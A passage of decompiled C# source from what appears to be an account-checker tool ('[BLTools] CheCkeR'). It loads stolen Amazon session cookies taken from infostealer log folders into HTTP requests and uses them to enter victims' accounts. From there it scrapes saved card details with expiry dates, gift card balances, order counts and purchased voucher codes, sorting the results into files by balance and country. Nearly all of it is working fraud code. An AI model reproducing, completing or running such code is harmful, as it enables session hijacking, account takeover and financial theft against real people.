											})[5].Contains("ubid-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("x-acb")))
											{
												if (!text2.Contains("SA"))
												{
													text2 += "SA ";
												}
												CS$<>8__locals1.country = "SA";
											}
											httpRequest.Cookies.Add(text3.Split(new char[]
											{
												'\t'
											})[5], text3.Split(new char[]
											{
												'\t'
											})[6]);
											if (MainWindow.amazon_t)
											{
												double num19 = this.ConvertToUnixTimestamp(this.timestp);
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													num19.ToString(),
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
											else
											{
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[4],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
										}
										if (text3.Split(new char[]
										{
											'\t'
										})[0] == ".amazon.se" && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
										{
											'\t'
										})[5]))
										{
											if (text3.Split(new char[]
											{
												'\t'
											})[0] == ".amazon.se" && (text3.Split(new char[]
											{
												'\t'
											})[5].Contains("at-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("ubid-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("x-acb")))
											{
												if (!text2.Contains("SE"))
												{
													text2 += "SE ";
												}
												CS$<>8__locals1.country = "SE";
											}
											httpRequest.Cookies.Add(text3.Split(new char[]
											{
												'\t'
											})[5], text3.Split(new char[]
											{
												'\t'
											})[6]);
											if (MainWindow.amazon_t)
											{
												double num20 = this.ConvertToUnixTimestamp(this.timestp);
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													num20.ToString(),
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
											else
											{
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[4],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
										}
										if (text3.Split(new char[]
										{
											'\t'
										})[0] == ".amazon.com.tr" && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
										{
											'\t'
										})[5]))
										{
											if (text3.Split(new char[]
											{
												'\t'
											})[0] == ".amazon.com.tr" && (text3.Split(new char[]
											{
												'\t'
											})[5].Contains("at-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("ubid-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("x-acb")))
											{
												if (!text2.Contains("TR"))
												{
													text2 += "TR ";
												}
												CS$<>8__locals1.country = "TR";
											}
											httpRequest.Cookies.Add(text3.Split(new char[]
											{
												'\t'
											})[5], text3.Split(new char[]
											{
												'\t'
											})[6]);
											if (MainWindow.amazon_t)
											{
												double num21 = this.ConvertToUnixTimestamp(this.timestp);
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													num21.ToString(),
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
											else
											{
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[4],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
										}
									}
									catch (Exception)
									{
									}
								}
							}
						}
						if ((!httpRequest.Cookies.ToString().Contains("at-main") || !httpRequest.Cookies.ToString().Contains("ubid-main") || !httpRequest.Cookies.ToString().Contains("x-main")) && (!httpRequest.Cookies.ToString().Contains("at-acb") || !httpRequest.Cookies.ToString().Contains("ubid-acb") || !httpRequest.Cookies.ToString().Contains("x-acb")))
						{
							result = "false";
							break;
						}
						httpRequest.AddHeader("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8");
						string text4 = string.Empty;
						string domen = string.Empty;
						if (CS$<>8__locals1.country == "US")
						{
							domen = "https://www.amazon.com";
						}
						if (CS$<>8__locals1.country == "DE")
						{
							domen = "https://www.amazon.de";
						}
						if (CS$<>8__locals1.country == "FR")
						{
							domen = "https://www.amazon.fr";
						}
						if (CS$<>8__locals1.country == "CA")
						{
							domen = "https://www.amazon.ca";
						}
						if (CS$<>8__locals1.country == "PL")
						{
							domen = "https://www.amazon.pl";
						}
						if (CS$<>8__locals1.country == "ES")
						{
							domen = "https://www.amazon.es";
						}
						if (CS$<>8__locals1.country == "IT")
						{
							domen = "https://www.amazon.it";
						}
						if (CS$<>8__locals1.country == "UK")
						{
							domen = "https://www.amazon.co.uk";
						}
						if (CS$<>8__locals1.country == "AE")
						{
							domen = "https://www.amazon.ae";
						}
						if (CS$<>8__locals1.country == "SG")
						{
							domen = "https://www.amazon.sg";
						}
						if (CS$<>8__locals1.country == "NL")
						{
							domen = "https://www.amazon.nl";
						}
						if (CS$<>8__locals1.country == "JP")
						{
							domen = "https://www.amazon.co.jp";
						}
						if (CS$<>8__locals1.country == "BR")
						{
							domen = "https://www.amazon.com.br";
						}
						if (CS$<>8__locals1.country == "CN")
						{
							domen = "https://www.amazon.cn";
						}
						if (CS$<>8__locals1.country == "EG")
						{
							domen = "https://www.amazon.eg";
						}
						if (CS$<>8__locals1.country == "IN")
						{
							domen = "https://www.amazon.in";
						}
						if (CS$<>8__locals1.country == "MX")
						{
							domen = "https://www.amazon.com.mx";
						}
						if (CS$<>8__locals1.country == "SA")
						{
							domen = "https://www.amazon.sa";
						}
						if (CS$<>8__locals1.country == "SE")
						{
							domen = "https://www.amazon.se";
						}
						if (CS$<>8__locals1.country == "TR")
						{
							domen = "https://www.amazon.com.tr";
						}
						if (httpRequest.Cookies.ToString().Contains("at-main") && httpRequest.Cookies.ToString().Contains("ubid-main") && httpRequest.Cookies.ToString().Contains("x-main"))
						{
							domen = "https://www.amazon.com";
							CS$<>8__locals1.country = "US";
						}
						text4 = httpRequest.Get(domen + "/cpe/yourpayments/wallet", null).ToString();
						int num23;
						if (text4.Contains("\"customerID\":\""))
						{
							Random random = new Random();
							int num22 = random.Next(100000, 999999);
							string text5 = string.Empty;
							if (MainWindow.amazon_i)
							{
								try
								{
									string text6 = Alphaleonis.Win32.Filesystem.Path.GetDirectoryName(link);
									if (Alphaleonis.Win32.Filesystem.File.Exists(text6.Replace("Browsers", "").Replace("_Cookies", "") + "ip.txt"))
									{
										text6 = text6.Replace("Browsers", "").Replace("_Cookies", "") + "ip.txt";
									}
									if (Alphaleonis.Win32.Filesystem.File.Exists(text6.Replace("Browsers", "").Replace("Cookies", "") + "UserInformation.txt"))
									{
										text6 = text6.Replace("Browsers", "").Replace("Cookies", "") + "UserInformation.txt";
									}
									if (Alphaleonis.Win32.Filesystem.File.Exists(text6))
									{
										string[] array4 = Alphaleonis.Win32.Filesystem.File.ReadAllLines(text6);
										if (array4.Length != 0)
										{
											for (int i = 0; i < array4.Length; i = num23 + 1)
											{
												if (array4[i].Contains("IP:"))
												{
													text5 = "\r\nIP: " + array4[i].Replace(" ", "").Replace("IP:", "").Trim();
												}
												num23 = i;
											}
										}
									}
								}
								catch
								{
								}
							}
							string text7 = this.resfold + "\\Amazon";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text7))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text7);
							}
							MainWindow.Pars(text4, "\"customerID\":\"", "\"", 0);
							string text8 = string.Empty;
							int cccount = 0;
							if (text4.Contains("<div class=\"a-row apx-wallet-desktop-payment-method-selectable-tab-css\">") || text4.Contains("<div class=\"a-section a-spacing-small pmts-credit-cards\">"))
							{
								if (text4.Contains("<div class=\"a-row apx-wallet-desktop-payment-method-selectable-tab-css\">"))
								{
									string str = MainWindow.Pars(text4, "<div class=\"a-row apx-wallet-desktop-payment-method-selectable-tab-css\">", "class=\"a-link-normal apx-wallet-add-link\"", 0);
									string[] array5 = str.Substrings("<span class=\"a-size-base apx-wallet-tab-pm-name-text a-text-bold\">", "</span>", StringComparison.Ordinal);
									string[] array6 = str.Substrings("<span class=\"a-size-small pmts-instrument-number-tail\"><span>", "</span>", StringComparison.Ordinal);
									if (array5.Length != 0 && array6.Length != 0)
									{
										if (array5.Length == array6.Length)
										{
											for (int j = 0; j < array5.Length; j = num23 + 1)
											{
												if (array5[j] != "" && array6[j] != "")
												{
													text8 = string.Concat(new string[]
													{
														text8,
														array5[j],
														" - ",
														array6[j],
														"\r\n"
													});
												}
												num23 = j;
											}
										}
									}
									else
									{
										text8 = "No Credit Cards\r\n";
									}
									cccount = array5.Length;
								}
								if (text4.Contains("<div class=\"a-section a-spacing-small pmts-credit-cards\">"))
								{
									string str2 = string.Empty;
									if (text4.Contains("<div class=\"a-section a-spacing-small pmts-bank-accounts\">"))
									{
										str2 = MainWindow.Pars(text4, "<div class=\"a-section a-spacing-small pmts-credit-cards\">", "<div class=\"a-section a-spacing-small pmts-bank-accounts\">", 0);
									}
									else
									{
										str2 = MainWindow.Pars(text4, "<div class=\"a-section a-spacing-small pmts-credit-cards\">", "<div class=\"a-section a-spacing-small pmts-balance-list\">", 0);
									}
									string[] array7 = str2.Substrings("span class=\"a-size-base pmts-instrument-display-name\">", "</span>", StringComparison.Ordinal);
									string[] array8 = str2.Substrings("<span class=\"a-letter-space\"></span><span>", "</span>", StringComparison.Ordinal);
									string[] array9 = str2.Substrings("<span class=\"a-size-base a-color-secondary\">", "</span>", StringComparison.Ordinal);
									if (array7.Length != 0 && array8.Length != 0 && array9.Length != 0)
									{
										if (array7.Length == array8.Length && array7.Length == array9.Length)
										{
											for (int k = 0; k < array7.Length; k = num23 + 1)
											{
												if (array7[k] != "" && array8[k] != "" && array9[k] != "")
												{
													text8 = string.Concat(new string[]
													{
														text8,
														array7[k],
														" - ",
														array8[k],
														" Exp: ",
														array9[k],
														"\r\n"
													});
												}
												num23 = k;
											}
										}
									}
									else
									{
										text8 = "No Credit Cards\r\n";
									}
									cccount = array7.Length;
								}
							}
							else
							{
								text8 = "ErrorCheck\r\n";
							}
							string giftcardbalance = string.Empty;
							if (text4.Contains("<div class=\"a-row apx-wallet-tab-pm-description\"><span>") || text4.Contains("<span class=\"a-size-base pmts-portal-mpo-gc-balance\">"))
							{
								if (text4.Contains("<div class=\"a-row apx-wallet-tab-pm-description\"><span>"))
								{
									giftcardbalance = MainWindow.Pars(text4, "<div class=\"a-row apx-wallet-tab-pm-description\"><span>", "</span>", 0);
								}
								if (text4.Contains("<span class=\"a-size-base pmts-portal-mpo-gc-balance\">"))
								{
									giftcardbalance = MainWindow.Pars(text4, "<span class=\"a-size-base pmts-portal-mpo-gc-balance\">", "</span>", 0);
								}
								giftcardbalance = giftcardbalance.Replace(":", "").Replace("Balance", "").Replace("Saldo", "").Replace("Solde", "").Replace("Solde", "").Replace("Guthaben", "").Replace("Bakiye", "").Replace("Zůstatek", "").Trim();
							}
							else
							{
								text4 = httpRequest.Get(domen + "/gc/balance/", null).ToString();
								if (text4.Contains("<span id=\"gc-ui-balance-gc-balance-value\" class=\"a-color-success a-text-bold\">"))
								{
									string strSource = MainWindow.Pars(text4, "<span id=\"gc-ui-balance-gc-balance-value\" class=\"a-color-success a-text-bold\"", "/span>", 0);
									giftcardbalance = MainWindow.Pars(strSource, ">", "<", 0).Trim();
								}
								else
								{
									giftcardbalance = "ErrorCheck";
								}
								giftcardbalance = giftcardbalance.Trim();
							}
							text4 = httpRequest.Get(domen + "/cpe/yourpayments/transactions", null).ToString();
							int ordersnum = 0;
							if (text4.Contains("?orderID="))
							{
								string[] array10 = text4.Substrings("?orderID=", "\"", StringComparison.Ordinal);
								ordersnum = array10.Length;
							}
							text4 = httpRequest.Get(domen + "/gp/swvgdtt/your-account/manage-downloads.html/ref=dsvdp_note?ie=UTF8", null).ToString();
							string text9 = string.Empty;
							int giftscnt = 0;
							if (text4.Contains("\" width=\"72\" alt=\"") || text4.Contains("ref=dsvrt_myd_asin_block\">"))
							{
								string[] array11 = text4.Substrings("\" width=\"72\" alt=\"", "\"", StringComparison.Ordinal);
								string[] array12 = text4.Substrings("<nobr>", "<a", StringComparison.Ordinal);
								string[] array13 = text4.Substrings("<span style=\"font-weight: bold;\">", "</span>", StringComparison.Ordinal);
								if (array11.Length != 0)
								{
									for (int l = 0; l < array11.Length; l = num23 + 1)
									{
										num23 = giftscnt;
										giftscnt = num23 + 1;
										text9 = string.Concat(new string[]
										{
											text9,
											array11[l].Trim(),
											"\r\n\t",
											array12[l].Trim(),
											"\r\n\tVoucher Code: ",
											array13[l].Trim(),
											"\r\n"
										});
										num23 = l;
									}
								}
								else
								{
									text9 = "No Purchased Gifts\r\n";
								}
							}
							else
							{
								text9 = "No Purchased Gifts\r\n";
							}
							if (this.soft)
							{
								if (giftcardbalance == "ErrorCheck" || giftcardbalance == "$0.00" || giftcardbalance == "£0.00" || giftcardbalance == "0,00 $" || giftcardbalance == "¥0" || giftcardbalance == "0,00 zł" || giftcardbalance == "الرصيد $0.00" || giftcardbalance == "EUR 0,00" || giftcardbalance == "US$\u00a00,00" || giftcardbalance == "AED\u00a00.00" || giftcardbalance == "0,00 kr" || giftcardbalance == "₺0,00" || giftcardbalance == "R$\u00a00,00" || giftcardbalance == "₹0.00")
								{
									if (giftcardbalance == "ErrorCheck")
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text7 + "\\ErrorBalanceCheck.txt", string.Concat(new string[]
										{
											link,
											text5,
											"\r\nDomain: ",
											CS$<>8__locals1.country,
											" - ",
											domen,
											" | GiftCard Balance: ",
											giftcardbalance,
											" | Orders: ",
											ordersnum.ToString(),
											"\r\n-----CreditCards (",
											cccount.ToString(),
											")-----\r\n",
											text8,
											"-----Purchased Gifts (",
											giftscnt.ToString(),
											")-----\r\n",
											text9,
											"---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
								}
								else
								{
									base.Dispatcher.BeginInvoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = CS$<>8__locals1.<>4__this.textBox11;
										textBox.Text = string.Concat(new string[]
										{
											textBox.Text,
											"[Amazon] : GiftCardBalance: ",
											giftcardbalance,
											" | Purchased Gifts: ",
											giftscnt.ToString(),
											" | Orders: ",
											ordersnum.ToString(),
											" | Domain: ",
											CS$<>8__locals1.country,
											" - ",
											domen,
											" | CreditCards: ",
											cccount.ToString(),
											"\r\n"
										});
									}), Array.Empty<object>());
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text7 + "\\GiftCardBalance.txt", string.Concat(new string[]
									{
										link,
										text5,
										"\r\nDomain: ",
										CS$<>8__locals1.country,
										" - ",
										domen,
										" | GiftCard Balance: ",
										giftcardbalance,
										" | Orders: ",
										ordersnum.ToString(),
										"\r\n-----CreditCards (",
										cccount.ToString(),
										")-----\r\n",
										text8,
										"-----Purchased Gifts (",
										giftscnt.ToString(),
										")-----\r\n",
										text9,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text7 + "\\GiftCardBalance\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text7 + "\\GiftCardBalance\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text7,
										"\\GiftCardBalance\\[",
										giftcardbalance,
										"] [",
										giftscnt.ToString(),
										" gifts] [",
										ordersnum.ToString(),
										" orders] [",
										cccount.ToString(),
										" CC] [",
										text2.Remove(text2.Length - 1),
										"] [",
										num22.ToString(),
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										text5,
										"\r\nDomain: ",
										CS$<>8__locals1.country,
										" - ",
										domen,
										" | GiftCard Balance: ",
										giftcardbalance,
										" | Orders: ",
										ordersnum.ToString(),
										"\r\n-----CreditCards (",
										cccount.ToString(),
										")-----\r\n",
										text8,
										"-----Purchased Gifts (",
										giftscnt.ToString(),
										")-----\r\n",
										text9,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (MainWindow.amazon_sfl)
								{
									this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text7,
										"\\[BLTools] Full Logs\\[",
										giftcardbalance,
										"] [",
										cccount.ToString(),
										" CC] [",
										ordersnum.ToString(),
										" orders] ",
										folder
									}));
									string text10 = string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text7,
										"\\[BLTools] Full Logs\\[",
										giftcardbalance,
										"] [",
										cccount.ToString(),
										" CC] [",
										ordersnum.ToString(),
										" orders] ",
										folder,
										"\\[BLTools] CheCkeR"
									});
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text10))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text10);
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										text10,
										"\\[",
										giftcardbalance,
										"] [",
										ordersnum.ToString(),
										" orders] [",
										cccount.ToString(),
										" CC] [",
										text2.Remove(text2.Length - 1),
										"] [",
										giftscnt.ToString(),
										" gifts].txt"
									}), string.Concat(new string[]
									{
										link,
										text5,
										"\r\nDomain: ",
										CS$<>8__locals1.country,
										" - ",
										domen,
										" | GiftCard Balance: ",
										giftcardbalance,
										" | Orders: ",
										ordersnum.ToString(),
										"\r\n-----CreditCards (",
										cccount.ToString(),
										")-----\r\n",
										text8,
										"-----Purchased Gifts (",
										giftscnt.ToString(),
										")-----\r\n",
										text9,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									Alphaleonis.Win32.Filesystem.File.AppendAllText(text10 + "\\cookies_" + giftcardbalance + ".txt", text);
								}
								string text11 = this.resfold + "\\Amazon Cookies";
								if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text11))
								{
									Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text11);
								}
								Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
								{
									this.PathToFolder,
									"\\",
									text11,
									"\\[",
									giftcardbalance,
									"] [",
									ordersnum.ToString(),
									" orders] [",
									cccount.ToString(),
									" CC] [",
									text2.Remove(text2.Length - 1),
									"] [",
									giftscnt.ToString(),
									" gifts] [",
									num22.ToString(),
									"].txt"
								}), text);
								if (text2.Contains("US"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text7 + "\\US\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text7 + "\\US\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text7,
										"\\US\\[",
										giftcardbalance,
										"] [",
										giftscnt.ToString(),
										" gifts] [",
										ordersnum.ToString(),
										" orders] [",
										cccount.ToString(),
										" CC] [",
										text2.Remove(text2.Length - 1),
										"] [",
										num22.ToString(),
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										text5,
										"\r\nDomain: ",
										CS$<>8__locals1.country,
										" - ",
										domen,
										" | GiftCard Balance: ",
										giftcardbalance,
										" | Orders: ",
										ordersnum.ToString(),
										"\r\n-----CreditCards (",
										cccount.ToString(),
										")-----\r\n",
										text8,
										"-----Purchased Gifts (",
										giftscnt.ToString(),
										")-----\r\n",
										text9,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (text2.Contains("DE"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text7 + "\\DE\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text7 + "\\DE\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text7,
										"\\DE\\[",
										giftcardbalance,
										"] [",
										giftscnt.ToString(),
										" gifts] [",
										ordersnum.ToString(),
										" orders] [",
										cccount.ToString(),
										" CC] [",
										text2.Remove(text2.Length - 1),
										"] [",
										num22.ToString(),
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										text5,
										"\r\nDomain: ",
										CS$<>8__locals1.country,
										" - ",
										domen,
										" | GiftCard Balance: ",
										giftcardbalance,
										" | Orders: ",
										ordersnum.ToString(),
										"\r\n-----CreditCards (",
										cccount.ToString(),
										")-----\r\n",
										text8,
										"-----Purchased Gifts (",
										giftscnt.ToString(),
										")-----\r\n",
										text9,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (text2.Contains("CA"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text7 + "\\CA\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text7 + "\\CA\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text7,
										"\\CA\\[",
										giftcardbalance,
										"] [",
										giftscnt.ToString(),
										" gifts] [",
										ordersnum.ToString(),
										" orders] [",
										cccount.ToString(),
										" CC] [",
										text2.Remove(text2.Length - 1),
										"] [",
										num22.ToString(),
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										text5,
										"\r\nDomain: ",
										CS$<>8__locals1.country,
										" - ",
										domen,
										" | GiftCard Balance: ",
										giftcardbalance,
										" | Orders: ",
										ordersnum.ToString(),
										"\r\n-----CreditCards (",
										cccount.ToString(),
										")-----\r\n",
										text8,
										"-----Purchased Gifts (",
										giftscnt.ToString(),
										")-----\r\n",
										text9,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (text2.Contains("IT"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text7 + "\\IT\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text7 + "\\IT\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text7,
										"\\IT\\[",
										giftcardbalance,
										"] [",
										giftscnt.ToString(),
										" gifts] [",
										ordersnum.ToString(),
										" orders] [",
										cccount.ToString(),
										" CC] [",
										text2.Remove(text2.Length - 1),
										"] [",
										num22.ToString(),
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										text5,
										"\r\nDomain: ",
										CS$<>8__locals1.country,
										" - ",
										domen,
										" | GiftCard Balance: ",
										giftcardbalance,
										" | Orders: ",
										ordersnum.ToString(),
										"\r\n-----CreditCards (",
										cccount.ToString(),
										")-----\r\n",
										text8,
										"-----Purchased Gifts (",
										giftscnt.ToString(),
										")-----\r\n",
										text9,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (text2.Contains("ES"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text7 + "\\ES\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text7 + "\\ES\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text7,
										"\\ES\\[",
										giftcardbalance,
										"] [",
										giftscnt.ToString(),
										" gifts] [",
										ordersnum.ToString(),
										" orders] [",
										cccount.ToString(),
										" CC] [",
										text2.Remove(text2.Length - 1),
										"] [",
										num22.ToString(),
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										text5,
										"\r\nDomain: ",
										CS$<>8__locals1.country,
										" - ",
										domen,
										" | GiftCard Balance: ",
										giftcardbalance,
										" | Orders: ",
										ordersnum.ToString(),
										"\r\n-----CreditCards (",
										cccount.ToString(),
										")-----\r\n",
										text8,
										"-----Purchased Gifts (",
										giftscnt.ToString(),
										")-----\r\n",
										text9,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (text2.Contains("UK"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text7 + "\\UK\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text7 + "\\UK\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text7,
										"\\UK\\[",
										giftcardbalance,
										"] [",
										giftscnt.ToString(),
										" gifts] [",
										ordersnum.ToString(),
										" orders] [",
										cccount.ToString(),
										" CC] [",
										text2.Remove(text2.Length - 1),
										"] [",
										num22.ToString(),
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										text5,
										"\r\nDomain: ",
										CS$<>8__locals1.country,
										" - ",
										domen,
										" | GiftCard Balance: ",
										giftcardbalance,
										" | Orders: ",
										ordersnum.ToString(),
										"\r\n-----CreditCards (",
										cccount.ToString(),
										")-----\r\n",
										text8,
										"-----Purchased Gifts (",
										giftscnt.ToString(),
										")-----\r\n",
										text9,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (giftscnt > 0)
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text7 + "\\PurchasedGifts.txt", string.Concat(new string[]
									{
										link,
										text5,
										"\r\nDomain: ",
										CS$<>8__locals1.country,
										" - ",
										domen,
										" | GiftCard Balance: ",
										giftcardbalance,
										" | Orders: ",
										ordersnum.ToString(),
										"\r\n-----CreditCards (",
										cccount.ToString(),
										")-----\r\n",
										text8,
										"-----Purchased Gifts (",
										giftscnt.ToString(),
										")-----\r\n",
										text9,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text7 + "\\PurchasedGifts\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text7 + "\\PurchasedGifts\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text7,
										"\\PurchasedGifts\\[",
										giftcardbalance,
										"] [",
										giftscnt.ToString(),
										" gifts] [",
										ordersnum.ToString(),
										" orders] [",
										cccount.ToString(),
										" CC] [",
										text2.Remove(text2.Length - 1),
										"] [",
										num22.ToString(),
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										text5,
										"\r\nDomain: ",
										CS$<>8__locals1.country,
										" - ",
										domen,
										" | GiftCard Balance: ",
										giftcardbalance,
										" | Orders: ",
										ordersnum.ToString(),
										"\r\n-----CreditCards (",
										cccount.ToString(),
										")-----\r\n",
										text8,
										"-----Purchased Gifts (",
										giftscnt.ToString(),
										")-----\r\n",
										text9,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (ordersnum > 0)
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text7 + "\\Orders.txt", string.Concat(new string[]
									{
										link,
										text5,
										"\r\nDomain: ",
										CS$<>8__locals1.country,
										" - ",
										domen,
										" | GiftCard Balance: ",
										giftcardbalance,
										" | Orders: ",
										ordersnum.ToString(),
										"\r\n-----CreditCards (",
										cccount.ToString(),
										")-----\r\n",
										text8,
										"-----Purchased Gifts (",
										giftscnt.ToString(),
										")-----\r\n",
										text9,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text7 + "\\Orders\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text7 + "\\Orders\\");
									}
